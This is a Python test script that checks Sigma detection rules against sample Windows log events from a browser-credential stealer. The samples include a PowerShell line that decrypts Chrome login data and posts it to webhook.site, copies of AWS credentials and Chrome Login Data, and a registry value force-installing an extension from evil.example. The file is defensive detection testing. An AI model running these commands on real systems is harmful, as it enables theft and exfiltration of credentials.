"""Replay Chapter 1 Sigma-only rules (SerDia PowerShell stealer and browser credential abuse)."""

import argparse
from pathlib import Path

from advanced_negatives import lib
from windows_correlations import check_cases

SYS = "C:\\Windows\\System32\\"
PS = SYS + r"WindowsPowerShell\v1.0\powershell.exe"

CASES = {
    "ps_script_win_credential_browser_webhook_harvest": [
        (
            "SerDia-style DPAPI + Login Data harvest posted to webhook.site",
            [
                {
                    "ScriptBlockText": (
                        "$b = [System.Security.Cryptography.ProtectedData]::Unprotect($d,$null,0);"
                        '$p = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data";'
                        "Invoke-RestMethod -Uri https://webhook.site/abc -Method Post -Body $b"
                    )
                }
            ],
            1,
        ),
        (
            "SSH + AWS harvest staged with Compress-Archive",
            [
                {
                    "ScriptBlockText": (
                        "Copy-Item $HOME\\.aws\\credentials $env:TEMP\\s;"
                        "Compress-Archive -Path $env:TEMP\\s -DestinationPath $env:TEMP\\out.zip"
                    )
                }
            ],
            1,
        ),
    ],
    "proc_creation_win_browser_debugging_or_cred_theft": [
        (
            "Chrome launched with remote debugging from PowerShell",
            [
                {
                    "Image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                    "CommandLine": "chrome.exe --headless --remote-debugging-port=9222",
                    "ParentImage": PS,
                }
            ],
            1,
        ),
        (
            "cmd copying Chrome Login Data",
            [
                {
                    "Image": SYS + "cmd.exe",
                    "CommandLine": (
                        r'cmd.exe /c copy "%LOCALAPPDATA%\Google\Chrome\User Data\Default'
                        r'\Login Data" C:\Users\Public\ld.db'
                    ),
                }
            ],
            1,
        ),
    ],
    "registry_set_win_browser_extension_forcelist": [
        (
            "reg.exe writing Chrome ExtensionInstallForcelist",
            [
                {
                    "Image": SYS + "reg.exe",
                    "TargetObject": (
                        r"HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist\1"
                    ),
                    "Details": "evilid;https://evil.example/ext.xml",
                }
            ],
            1,
        ),
    ],
    "file_event_win_browser_extension_non_browser_write": [
        (
            "PowerShell dropping Chrome extension manifest.json",
            [
                {
                    "Image": PS,
                    "TargetFilename": (
                        r"C:\Users\alice\AppData\Local\Google\Chrome\User Data\Default"
                        r"\Extensions\evilid\1.0\manifest.json"
                    ),
                }
            ],
            1,
        ),
    ],
}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for name, cases in CASES.items():
        artifact = artifacts[name]
        negatives = [
            (entry["reason"], [entry["fields"]], 0)
            for entry in artifact.meta["rustinel"]["negatives"]
        ]
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
